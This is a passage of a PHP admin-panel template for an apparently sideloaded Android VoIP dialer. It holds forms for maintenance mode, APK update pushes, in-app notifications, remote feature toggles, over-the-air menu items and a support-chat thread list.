                                <span class="icon-badge icon-badge-sm" style="--c: var(--crimson);"><?= icon_svg('lock', 15) ?></span>
                                <span>Lock App Screen (Blocking Mode)</span>
                            </span>
                            <input type="checkbox" name="maintenance_blocking" value="1" <?= $maintBlocking ? 'checked' : '' ?>>
                        </label>
                        <label>Title</label>
                        <input type="text" name="maintenance_title" value="<?= h($maintTitle) ?>" required>
                        <label>Message</label>
                        <textarea name="maintenance_message"><?= h($maintMsg) ?></textarea>
                        <label>Live Countdown End Date &amp; Time</label>
                        <input id="maintUntilInput" type="datetime-local" name="maintenance_until_dt" value="<?= h($maintUntilInput) ?>">
                        <div class="preset-row">
                            <button type="button" class="preset-btn" onclick="setOffsetTime('maintUntilInput', 15)">+15m</button>
                            <button type="button" class="preset-btn" onclick="setOffsetTime('maintUntilInput', 30)">+30m</button>
                            <button type="button" class="preset-btn" onclick="setOffsetTime('maintUntilInput', 60)">+1h</button>
                            <button type="button" class="preset-btn" onclick="setOffsetTime('maintUntilInput', 180)">+3h</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('maintUntilInput').value=''">Clear</button>
                        </div>
                        <label>Text ETA Label (Optional)</label>
                        <input type="text" name="maintenance_eta" value="<?= h($maintEta) ?>" placeholder="e.g. 30 minutes">
                        <button class="btn" type="submit" style="width:100%;"><?= icon_svg('wrench', 15) ?> Save Maintenance</button>
                    </form>
                </div>

                <!-- App Update Control Card -->
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('download', 20) ?></span>
                            <div>
                                <h2>App Update Control</h2>
                                <small>Push new APK release + deadline timer</small>
                            </div>
                        </div>
                        <span class="pill <?= $updEnabled ? 'pill-green' : 'pill-gray' ?>"><?= $updEnabled ? 'LIVE ON' : 'OFF' ?></span>
                    </div>

                    <?php if ($updUntilTs > 0): ?>
                        <div class="mini-countdown" data-countdown-ts="<?= $updUntilTs ?>">
                            <div style="font-size:11px; font-weight:800; color:var(--emerald);">UPDATE COUNTDOWN TIMER</div>
                            <div class="mini-cd-grid">
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-d">00</div><div class="mini-cd-lbl">DAYS</div></div>
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-h">00</div><div class="mini-cd-lbl">HRS</div></div>
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-m">00</div><div class="mini-cd-lbl">MIN</div></div>
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-s">00</div><div class="mini-cd-lbl">SEC</div></div>
                            </div>
                        </div>
                    <?php endif; ?>

                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_update">
                        <label class="switch-tile">
                            <span style="display:flex; align-items:center; gap:9px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('download', 15) ?></span>
                                <span>Turn App Update Notice ON</span>
                            </span>
                            <input type="checkbox" name="update_enabled" value="1" <?= $updEnabled ? 'checked' : '' ?>>
                        </label>
                        <label class="switch-tile">
                            <span style="display:flex; align-items:center; gap:9px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('shield', 15) ?></span>
                                <span>Force Update (Mandatory)</span>
                            </span>
                            <input type="checkbox" name="update_force" value="1" <?= $updForce ? 'checked' : '' ?>>
                        </label>
                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px;">
                            <div>
                                <label>Version Code</label>
                                <input type="number" name="update_version_code" min="1" value="<?= h($updCode) ?>">
                            </div>
                            <div>
                                <label>Version Name</label>
                                <input type="text" name="update_version_name" value="<?= h($updName) ?>" placeholder="e.g. 3.0">
                            </div>
                        </div>
                        <label>APK Download Link (https://...)</label>
                        <input type="url" name="update_download_url" value="<?= h($updUrl) ?>" placeholder="https://salam864.shop/Salam_Caller/SalamCaller_v3.apk">
                        <label>Countdown Date &amp; Time (Optional)</label>
                        <input id="updUntilInput" type="datetime-local" name="update_until_dt" value="<?= h($updUntilInput) ?>">
                        <div class="preset-row">
                            <button type="button" class="preset-btn" onclick="setOffsetTime('updUntilInput', 60)">+1h</button>
                            <button type="button" class="preset-btn" onclick="setOffsetTime('updUntilInput', 1440)">+24h</button>
                            <button type="button" class="preset-btn" onclick="setOffsetTime('updUntilInput', 4320)">+3d</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('updUntilInput').value=''">Clear</button>
                        </div>
                        <label>Title &amp; What's New</label>
                        <input type="text" name="update_title" value="<?= h($updTitle) ?>">
                        <textarea name="update_message"><?= h($updMsg) ?></textarea>
                        <button class="btn btn-green" type="submit" style="width:100%;"><?= icon_svg('download', 15) ?> Save Update Settings</button>
                    </form>
                </div>

                <!-- Push Notification Bell Inbox Card -->
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--blue);"><?= icon_svg('bell', 20) ?></span>
                            <div>
                                <h2>Notification Inbox Broadcast</h2>
                                <small>Delivered silently to top Bell Icon (Zero disruptive popups)</small>
                            </div>
                        </div>
                        <span class="pill <?= !empty($notifHistoryRows) ? 'pill-blue' : 'pill-gray' ?>"><?= count($notifHistoryRows) ?> in Inbox</span>
                    </div>
                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="send_notification">
                        <label>Notification Title</label>
                        <input type="text" name="notif_title" placeholder="e.g. New Feature / Update Ready" required>
                        <label>Notification Message</label>
                        <textarea name="notif_message" placeholder="Write message, changelog or announcement for user Notification Bell..." required></textarea>
                        <label>Optional Action Link (https://...)</label>
                        <input type="url" name="notif_url" placeholder="https://salam864.shop/...">
                        <button class="btn" type="submit" style="width:100%;"><?= icon_svg('bell', 15) ?> Send to Notification Bell</button>
                    </form>

                    <?php if (!empty($notifHistoryRows)): ?>
                        <div class="notif-hist-box">
                            <div style="display:flex; justify-content:space-between; align-items:center; gap:8px;">
                                <span style="font-size:11px; font-weight:800; color:var(--blue);">IN-APP BELL HISTORY (<?= count($notifHistoryRows) ?>)</span>
                                <form method="post" style="margin:0;" onsubmit="return confirm('Delete all notification history from user inbox?');">
                                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                    <input type="hidden" name="act" value="clear_all_notifications">
                                    <button class="btn btn-red btn-sm" type="submit" style="padding:3px 9px; font-size:11px;">Clear All</button>
                                </form>
                            </div>
                            <?php foreach ($notifHistoryRows as $nRow):
                                $nActive = ((int)($nRow['is_active'] ?? 0)) === 1;
                                $nUrl = trim((string)($nRow['action_url'] ?? ''));
                            ?>
                                <div class="notif-hist-item">
                                    <div style="display:flex; justify-content:space-between; align-items:flex-start; gap:6px;">
                                        <div style="min-width:0; flex:1;">
                                            <div style="font-weight:800; font-size:13px; display:flex; align-items:center; gap:6px;">
                                                <span><?= h((string)$nRow['title']) ?></span>
                                                <?php if ($nActive): ?><span class="pill pill-green" style="font-size:10px; padding:2px 7px;">LATEST</span><?php endif; ?>
                                            </div>
                                            <div style="font-size:12px; color:#334155; margin-top:2px;"><?= h((string)$nRow['message']) ?></div>
                                            <?php if ($nUrl !== ''): ?>
                                                <div class="mono" style="font-size:11px; color:var(--blue); margin-top:3px; word-break:break-all;"><?= icon_svg('link', 11) ?> <?= h($nUrl) ?></div>
                                            <?php endif; ?>
                                            <div style="font-size:10.5px; color:var(--muted); margin-top:3px;"><?= date('d M Y, h:i A', (int)$nRow['created_at']) ?></div>
                                        </div>
                                        <form method="post" style="margin:0;">
                                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                            <input type="hidden" name="act" value="delete_notification">
                                            <input type="hidden" name="notif_id" value="<?= (int)$nRow['id'] ?>">
                                            <button class="btn btn-outline btn-sm" type="submit" title="Delete notification" style="padding:5px 8px; color:var(--crimson); border-color:#fecaca;"><?= icon_svg('trash', 13) ?></button>
                                        </form>
                                    </div>
                                </div>
                            <?php endforeach; ?>
                        </div>
                    <?php endif; ?>
                </div>
            </div>
        </section>

        <!-- Full App Feature Switchboard Grid -->
        <section id="features" class="module-sec" data-sec="features">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('sliders', 16) ?></span>
                    <span>Remote App Feature Controls (All Devices)</span>
                </h2>
            </div>

            <div class="card">
                <form method="post">
                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                    <input type="hidden" name="act" value="save_features">
                    <div class="grid-2" style="margin-bottom:14px;">
                        <label class="switch-tile" style="margin-bottom:0;">
                            <span style="display:flex; align-items:center; gap:10px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--cyan);"><?= icon_svg('globe', 16) ?></span>
                                <span>Allow SIP / VoIP Calling</span>
                            </span>
                            <input type="checkbox" name="feature_sip_enabled" value="1" <?= $featSip ? 'checked' : '' ?>>
                        </label>
                        <label class="switch-tile" style="margin-bottom:0;">
                            <span style="display:flex; align-items:center; gap:10px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('phone', 16) ?></span>
                                <span>Allow SIM 1 / SIM 2 Calling</span>
                            </span>
                            <input type="checkbox" name="feature_sim_enabled" value="1" <?= $featSim ? 'checked' : '' ?>>
                        </label>
                        <label class="switch-tile" style="margin-bottom:0;">
                            <span style="display:flex; align-items:center; gap:10px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('message', 16) ?></span>
                                <span>Allow SIM / SIP Messaging</span>
                            </span>
                            <input type="checkbox" name="feature_messaging_enabled" value="1" <?= $featMsg ? 'checked' : '' ?>>
                        </label>
                        <label class="switch-tile" style="margin-bottom:0;">
                            <span style="display:flex; align-items:center; gap:10px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--crimson);"><?= icon_svg('activity', 16) ?></span>
                                <span>Force Auto Call Recording ON</span>
                            </span>
                            <input type="checkbox" name="feature_force_record" value="1" <?= $featForceRec ? 'checked' : '' ?>>
                        </label>
                    </div>

                    <div style="border-top:1px solid var(--border); padding-top:14px; margin:14px 0;">
                        <div style="font-size:13px; font-weight:800; color:var(--cyan); margin-bottom:8px; display:flex; align-items:center; gap:8px;">
                            <?= icon_svg('wallet', 16) ?>
                            <span>Remote Live Balance API &amp; SIP Recharge URL Templates</span>
                        </div>
                        <label style="font-size:12px;">Live Balance API URL Template</label>
                        <input type="text" name="balance_api_template" value="<?= h($balanceApiTemplate) ?>" placeholder="https://salam864.shop/sip_api/api.php?domain:{domain}:user:{user}:port:{port}:pass:{pass}" class="mono">
                        <label style="font-size:12px;">SIP System Recharge Portal Template (e.g. https://{domain}/#recharge)</label>
                        <input type="text" name="sip_recharge_url_template" value="<?= h($sipRechargeUrlTemplate) ?>" placeholder="https://{domain}/#recharge" class="mono">
                        <div style="font-size:11.5px; color:var(--muted); margin-top:-6px; margin-bottom:10px;">
                            Supported placeholders: <span class="mono">{domain}</span>, <span class="mono">{user}</span>, <span class="mono">{port}</span>, <span class="mono">{pass}</span> — synced live without app reinstall.
                        </div>
                    </div>

                    <div style="border-top:1px solid var(--border); padding-top:14px; margin:14px 0;">
                        <div style="display:flex; justify-content:space-between; align-items:center; gap:10px; flex-wrap:wrap; margin-bottom:10px;">
                            <div style="font-size:14px; font-weight:800; color:var(--indigo); display:flex; align-items:center; gap:8px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('sliders', 15) ?></span>
                                <span>All App Screen &amp; Function Controls (<?= count($featureControls) ?> Items)</span>
                            </div>
                            <div style="display:flex; gap:6px; flex-wrap:wrap;">
                                <button type="button" class="btn btn-soft btn-sm" onclick="bulkToggleFeatures(true, false)"><?= icon_svg('check', 13) ?> Enable All</button>
                                <button type="button" class="btn btn-outline btn-sm" onclick="bulkToggleFeatures(true, null)"><?= icon_svg('wrench', 13) ?> Clear All Maint</button>
                            </div>
                        </div>

                        <div class="fc-toolbar">
                            <div class="fc-cat-tabs" id="fcCatTabs">
                                <button type="button" class="fc-cat-btn active" onclick="setFcCategory('all', this)"><?= icon_svg('grid', 13) ?> All (<?= count($featureControls) ?>)</button>
                                <button type="button" class="fc-cat-btn" onclick="setFcCategory('tabs', this)"><?= icon_svg('dialpad', 13) ?> App Tabs</button>
                                <button type="button" class="fc-cat-btn" onclick="setFcCategory('screens', this)"><?= icon_svg('wallet', 13) ?> Dialpad, History &amp; Chat</button>
                                <button type="button" class="fc-cat-btn" onclick="setFcCategory('sip_tools', this)"><?= icon_svg('globe', 13) ?> SIP Tools &amp; Balance</button>
                                <button type="button" class="fc-cat-btn" onclick="setFcCategory('system', this)"><?= icon_svg('sliders', 13) ?> System &amp; Theme</button>
                            </div>
                            <div style="display:flex; align-items:center; gap:8px; flex:1 1 220px; max-width:300px; position:relative;">
                                <input type="text" id="fcSearchInput" placeholder="Search function or key..." oninput="filterFeatureControls()" style="margin-bottom:0; padding-left:34px; background:#fff;">
                                <span style="position:absolute; left:11px; color:var(--muted); pointer-events:none; display:flex;"><?= icon_svg('search', 15) ?></span>
                            </div>
                        </div>

                        <div class="grid-2" id="fcCardsGrid">
                            <?php foreach ($featureControls as $fKey => $fCfg):
                                $meta = $featureCatalog[$fKey] ?? ['category' => 'system', 'icon' => 'sliders', 'color' => 'var(--blue)'];
                                $fcCat = (string)$meta['category'];
                                $fcIcon = (string)$meta['icon'];
                                $fcColor = (string)$meta['color'];
                                $isOn = !empty($fCfg['enabled']);
                                $isMaint = !empty($fCfg['maintenance']);
                                $stateCls = !$isOn ? 'fc-hidden' : ($isMaint ? 'fc-maint' : 'fc-live');
                                $pillCls = !$isOn ? 'pill-gray' : ($isMaint ? 'pill-amber' : 'pill-green');
                                $pillLbl = !$isOn ? 'HIDDEN' : ($isMaint ? 'MAINT' : 'VISIBLE');
                                $searchTxt = strtolower((string)$fCfg['label'] . ' ' . $fKey . ' ' . $fcCat);
                            ?>
                                <div class="fc-card <?= $stateCls ?>" data-fc-cat="<?= h($fcCat) ?>" data-fc-search="<?= h($searchTxt) ?>">
                                    <div class="fc-card-head">
                                        <div style="display:flex; align-items:center; gap:10px; min-width:0; flex:1;">
                                            <span class="icon-badge icon-badge-sm" style="--c: <?= h($fcColor) ?>;"><?= icon_svg($fcIcon, 16) ?></span>
                                            <div style="min-width:0;">
                                                <div style="display:flex; align-items:center; gap:6px; flex-wrap:wrap;">
                                                    <strong style="font-size:13.5px;"><?= h((string)$fCfg['label']) ?></strong>
                                                    <span class="pill <?= $pillCls ?> fc-state-pill" style="font-size:10px; padding:2px 7px;"><?= $pillLbl ?></span>
                                                </div>
                                                <div class="mono" style="font-size:11px; color:var(--muted);"><?= h($fKey) ?></div>
                                            </div>
                                        </div>
                                        <div style="display:flex; gap:6px; align-items:center;">
                                            <label class="switch-pill-wrap sw-green">
                                                <span style="color:var(--emerald);"><?= icon_svg('eye', 12) ?> Show</span>
                                                <input class="fc-enable-chk" type="checkbox" name="fc_enabled[<?= h($fKey) ?>]" value="1" <?= $isOn ? 'checked' : '' ?> onchange="onFcSwitchChange(this)">
                                            </label>
                                            <label class="switch-pill-wrap sw-amber">
                                                <span style="color:var(--amber);"><?= icon_svg('wrench', 12) ?> Maint</span>
                                                <input class="fc-maint-chk" type="checkbox" name="fc_maint[<?= h($fKey) ?>]" value="1" <?= $isMaint ? 'checked' : '' ?> onchange="onFcSwitchChange(this)">
                                            </label>
                                        </div>
                                    </div>
                                    <div style="display:grid; grid-template-columns:1fr 1fr; gap:8px;">
                                        <input type="text" name="fc_title[<?= h($fKey) ?>]" value="<?= h((string)($fCfg['title'] ?? '')) ?>" placeholder="Custom Title (optional)" style="margin-bottom:0; font-size:12px; padding:7px 9px; background:#fff;">
                                        <input type="text" name="fc_subtitle[<?= h($fKey) ?>]" value="<?= h((string)($fCfg['subtitle'] ?? '')) ?>" placeholder="Custom Subtitle (optional)" style="margin-bottom:0; font-size:12px; padding:7px 9px; background:#fff;">
                                    </div>
                                    <input type="text" name="fc_maint_msg[<?= h($fKey) ?>]" value="<?= h((string)($fCfg['maintenance_msg'] ?? '')) ?>" placeholder="Maintenance message when locked..." style="margin-top:8px; margin-bottom:0; font-size:12px; padding:7px 9px; background:#fff;">
                                </div>
                            <?php endforeach; ?>
                        </div>
                    </div>

                    <div style="border-top:1px solid var(--border); padding-top:14px; margin:14px 0;">
                        <div style="font-size:13px; font-weight:800; color:var(--blue); margin-bottom:10px; display:flex; align-items:center; gap:8px;">
                            <?= icon_svg('user', 16) ?>
                            <span>Developer &amp; About Icons Control (Toggle ON / OFF inside App Settings)</span>
                        </div>
                        <div class="grid-3">
                            <label class="switch-tile" style="margin-bottom:0; background:rgba(11,87,208,0.07);">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('user', 15) ?></span>
                                    <span>Show Whole Developer Card</span>
                                </span>
                                <input type="checkbox" name="dev_about_enabled" value="1" <?= $devAboutEnabled ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('phone', 15) ?></span>
                                    <span>Mobile Call</span>
                                </span>
                                <input type="checkbox" name="dev_mobile_call" value="1" <?= $devMobileCall ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('phone', 15) ?></span>
                                    <span>IP Call 1</span>
                                </span>
                                <input type="checkbox" name="dev_ip_call_1" value="1" <?= $devIpCall1 ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('phone', 15) ?></span>
                                    <span>IP Call 2</span>
                                </span>
                                <input type="checkbox" name="dev_ip_call_2" value="1" <?= $devIpCall2 ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('mail', 15) ?></span>
                                    <span>Official Mail</span>
                                </span>
                                <input type="checkbox" name="dev_mail" value="1" <?= $devMail ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--gmail);"><?= icon_svg('mail', 15) ?></span>
                                    <span>Gmail Icon</span>
                                </span>
                                <input type="checkbox" name="dev_gmail" value="1" <?= $devGmail ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--fb);"><?= icon_svg('facebook', 15) ?></span>
                                    <span>Facebook</span>
                                </span>
                                <input type="checkbox" name="dev_facebook" value="1" <?= $devFacebook ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--msgr);"><?= icon_svg('message', 15) ?></span>
                                    <span>Messenger</span>
                                </span>
                                <input type="checkbox" name="dev_messenger" value="1" <?= $devMessenger ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--tg);"><?= icon_svg('megaphone', 15) ?></span>
                                    <span>Telegram Channel</span>
                                </span>
                                <input type="checkbox" name="dev_tg_channel" value="1" <?= $devTgChannel ? 'checked' : '' ?>>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--tg);"><?= icon_svg('send', 15) ?></span>
                                    <span>Telegram ID</span>
                                </span>
                                <input type="checkbox" name="dev_tg_id" value="1" <?= $devTgId ? 'checked' : '' ?>>
                            </label>
                        </div>
                    </div>

                    <button class="btn" type="submit"><?= icon_svg('sliders', 15) ?> Apply All Feature, Item &amp; Developer Controls</button>
                </form>
            </div>

            <!-- Dynamic OTA App Tools & System Items Builder (Add / Edit / Delete without Reinstalling App) -->
            <div class="grid-2" style="margin-top:16px;">
                <div class="card" id="dynItemFormCard">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('grid', 20) ?></span>
                            <div>
                                <h2 id="dynFormHeading">Add / Edit App Function Item</h2>
                                <small>Push new tools or buttons directly to user app without APK reinstall</small>
                            </div>
                        </div>
                        <button type="button" class="btn btn-soft btn-sm" onclick="resetDynamicForm()">+ New Item</button>
                    </div>
                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_dynamic_item">
                        <input type="hidden" name="item_id" id="dynItemId" value="0">

                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px;">
                            <div>
                                <label>Function Title *</label>
                                <input type="text" name="dyn_title" id="dynTitle" placeholder="e.g. Support Portal" required>
                            </div>
                            <div>
                                <label>Subtitle</label>
                                <input type="text" name="dyn_subtitle" id="dynSubtitle" placeholder="e.g. 24/7 Reseller Desk">
                            </div>
                        </div>

                        <div style="display:grid; grid-template-columns:1fr 1fr 90px; gap:10px;">
                            <div>
                                <label>Icon</label>
                                <select name="dyn_icon" id="dynIcon">
                                    <option value="star">Star</option>
                                    <option value="globe">Globe / Web</option>
                                    <option value="phone">Phone</option>
                                    <option value="wallet">Wallet / Balance</option>
                                    <option value="card">Recharge Card</option>
                                    <option value="shield">Shield</option>
                                    <option value="settings">Tools / Gear</option>
                                    <option value="info">Info Notice</option>
                                    <option value="bell">Bell / Alert</option>
                                    <option value="download">Download</option>
                                    <option value="link">Link / URL</option>
                                    <option value="statement">Statement</option>
                                    <option value="forward">Call Forward</option>
                                </select>
                            </div>
                            <div>
                                <label>Color</label>
                                <select name="dyn_color" id="dynColor">
                                    <option value="#0B57D0">Google Blue</option>
                                    <option value="#1E8E3E">Emerald Green</option>
                                    <option value="#00838F">Cyan</option>
                                    <option value="#E37400">Amber Orange</option>
                                    <option value="#D93025">Crimson Red</option>
                                    <option value="#5E5CE6">Indigo</option>
                                </select>
                            </div>
                            <div>
                                <label>Order</label>
                                <input type="number" name="dyn_sort" id="dynSort" value="100">
                            </div>
                        </div>

                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px;">
                            <div>
                                <label>Action Type</label>
                                <select name="dyn_action_type" id="dynActionType">
                                    <option value="open_url">Open URL in Browser</option>
                                    <option value="dial">Dial Phone / SIP Number</option>
                                    <option value="notice">Show Notice Popup</option>
                                    <option value="balance_api">Open Balance API Show</option>
                                    <option value="sip_profile">Open SIP Profile</option>
                                    <option value="balance_recharge">Open Balance Recharge</option>
                                    <option value="blacklist">Open Blacklist</option>
                                    <option value="call_forwarding">Open Call Forwarding</option>
                                    <option value="statement">Open Account Statement</option>
                                </select>
                            </div>
                            <div>
                                <label>Action Value (URL / Number / Message)</label>
                                <input type="text" name="dyn_action_value" id="dynActionValue" placeholder="https://... or 096... or message">
                            </div>
                        </div>

                        <label>Maintenance Message (Shown if Maintenance ON)</label>
                        <input type="text" name="dyn_maint_msg" id="dynMaintMsg" placeholder="Optional maintenance notice text">

                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px; margin-bottom:12px;">
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('eye', 14) ?></span>
                                    <span>Enabled (Visible)</span>
                                </span>
                                <input type="checkbox" name="dyn_enabled" id="dynEnabled" value="1" checked>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span style="display:flex; align-items:center; gap:8px;">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('wrench', 14) ?></span>
                                    <span>Maintenance Mode</span>
                                </span>
                                <input type="checkbox" name="dyn_maint" id="dynMaint" value="1">
                            </label>
                        </div>

                        <button class="btn btn-green" type="submit" style="width:100%;" id="dynSubmitBtn"><?= icon_svg('grid', 15) ?> Save Dynamic App Item</button>
                    </form>
                </div>

                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--blue);"><?= icon_svg('list', 20) ?></span>
                            <div>
                                <h2>Live Dynamic App Items</h2>
                                <small>Edit, toggle ON/OFF, Maintenance, or Delete any custom item</small>
                            </div>
                        </div>
                        <span class="pill pill-blue"><?= count($dynamicItemsList) ?> Items</span>
                    </div>

                    <?php if (empty($dynamicItemsList)): ?>
                        <div style="text-align:center; padding:28px 14px; color:var(--muted); background:var(--surface-soft); border-radius:16px;">
                            No custom app items created yet. Use the form on the left to add new tools, portals, or services over the air.
                        </div>
                    <?php else: ?>
                        <div style="display:flex; flex-direction:column; gap:10px; max-height:540px; overflow-y:auto;">
                            <?php foreach ($dynamicItemsList as $dItem):
                                $dOn = !empty($dItem['is_enabled']);
                                $dM = !empty($dItem['in_maintenance']);
                            ?>
                                <div style="background:var(--surface-soft); border:1px solid var(--border); border-radius:16px; padding:12px;">
                                    <div style="display:flex; justify-content:space-between; align-items:flex-start; gap:8px;">
                                        <div style="min-width:0;">
                                            <div style="font-weight:800; font-size:14px; display:flex; align-items:center; gap:6px;">
                                                <span style="display:inline-block; width:10px; height:10px; border-radius:50%; background:<?= h((string)$dItem['color_hex']) ?>;"></span>
                                                <span><?= h((string)$dItem['title']) ?></span>
                                            </div>
                                            <div style="font-size:12px; color:var(--muted); margin-top:2px;">
                                                <?= h((string)($dItem['subtitle'] ?: $dItem['action_type'])) ?>
                                                <?php if ((string)$dItem['action_value'] !== ''): ?>
                                                    • <span class="mono"><?= h((string)$dItem['action_value']) ?></span>
                                                <?php endif; ?>
                                            </div>
                                        </div>
                                        <div style="display:flex; gap:5px; flex-wrap:wrap; justify-content:flex-end;">
                                            <span class="pill <?= $dOn ? 'pill-green' : 'pill-gray' ?>"><?= $dOn ? 'ON' : 'OFF' ?></span>
                                            <?php if ($dM): ?><span class="pill pill-amber">MAINT</span><?php endif; ?>
                                        </div>
                                    </div>
                                    <div style="display:flex; gap:8px; flex-wrap:wrap; align-items:center; margin-top:10px;">
                                        <button type="button" class="btn btn-soft btn-sm" onclick="editDynamicItem(<?= (int)$dItem['id'] ?>)"><?= icon_svg('sliders', 13) ?> Edit</button>
                                        <form method="post" style="margin:0;">
                                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                            <input type="hidden" name="act" value="toggle_dynamic_item">
                                            <input type="hidden" name="item_id" value="<?= (int)$dItem['id'] ?>">
                                            <input type="hidden" name="field" value="enabled">
                                            <input type="hidden" name="val" value="<?= $dOn ? '0' : '1' ?>">
                                            <label class="switch-pill-wrap sw-green">
                                                <span style="color:var(--emerald);"><?= icon_svg('eye', 12) ?> Show</span>
                                                <input type="checkbox" <?= $dOn ? 'checked' : '' ?> onchange="this.form.submit()">
                                            </label>
                                        </form>
                                        <form method="post" style="margin:0;">
                                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                            <input type="hidden" name="act" value="toggle_dynamic_item">
                                            <input type="hidden" name="item_id" value="<?= (int)$dItem['id'] ?>">
                                            <input type="hidden" name="field" value="maintenance">
                                            <input type="hidden" name="val" value="<?= $dM ? '0' : '1' ?>">
                                            <label class="switch-pill-wrap sw-amber">
                                                <span style="color:var(--amber);"><?= icon_svg('wrench', 12) ?> Maint</span>
                                                <input type="checkbox" <?= $dM ? 'checked' : '' ?> onchange="this.form.submit()">
                                            </label>
                                        </form>
                                        <form method="post" style="margin:0; margin-left:auto;" onsubmit="return confirm('Delete this custom app item?');">
                                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                            <input type="hidden" name="act" value="delete_dynamic_item">
                                            <input type="hidden" name="item_id" value="<?= (int)$dItem['id'] ?>">
                                            <button type="submit" class="btn btn-red btn-sm"><?= icon_svg('trash', 13) ?> Delete</button>
                                        </form>
                                    </div>
                                </div>
                            <?php endforeach; ?>
                        </div>
                    <?php endif; ?>
                </div>
            </div>
        </section>

        <!-- Messenger-Style Isolated 1-on-1 Live Chat Admin Section -->
        <section id="livechat" class="module-sec" data-sec="livechat">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('message', 16) ?></span>
                    <span>Live Support Chat (Private Per-User Messenger)</span>
                    <span id="liveChatUnreadPill" class="pill pill-red <?= $totalUnreadChat > 0 ? '' : 'hidden' ?>"><?= $totalUnreadChat ?> Unread</span>
                </h2>
            </div>

            <div class="messenger-wrap">
                <div class="chat-sidebar">
                    <input type="text" id="chatUserSearch" placeholder="Search user, SIP or model..." oninput="filterChatThreads()" style="margin-bottom:4px;">
                    <div class="chat-thread-list" id="chatThreadList">
                        <?php if (empty($chatUserThreads)): ?>
                            <div style="text-align:center; padding:24px; color:var(--muted); font-size:13px;">No devices registered yet.</div>
                        <?php else: ?>
                            <?php foreach ($chatUserThreads as $th):
                                $isSelected = ($th['device_id'] === $activeChatDevice);
                                $searchKey = strtolower($th['device_model'] . ' ' . $th['sip_username'] . ' ' . $th['device_id'] . ' ' . $th['device_serial']);
                            ?>
                                <a href="admin.php?chat_device=<?= rawurlencode($th['device_id']) ?>#livechat"
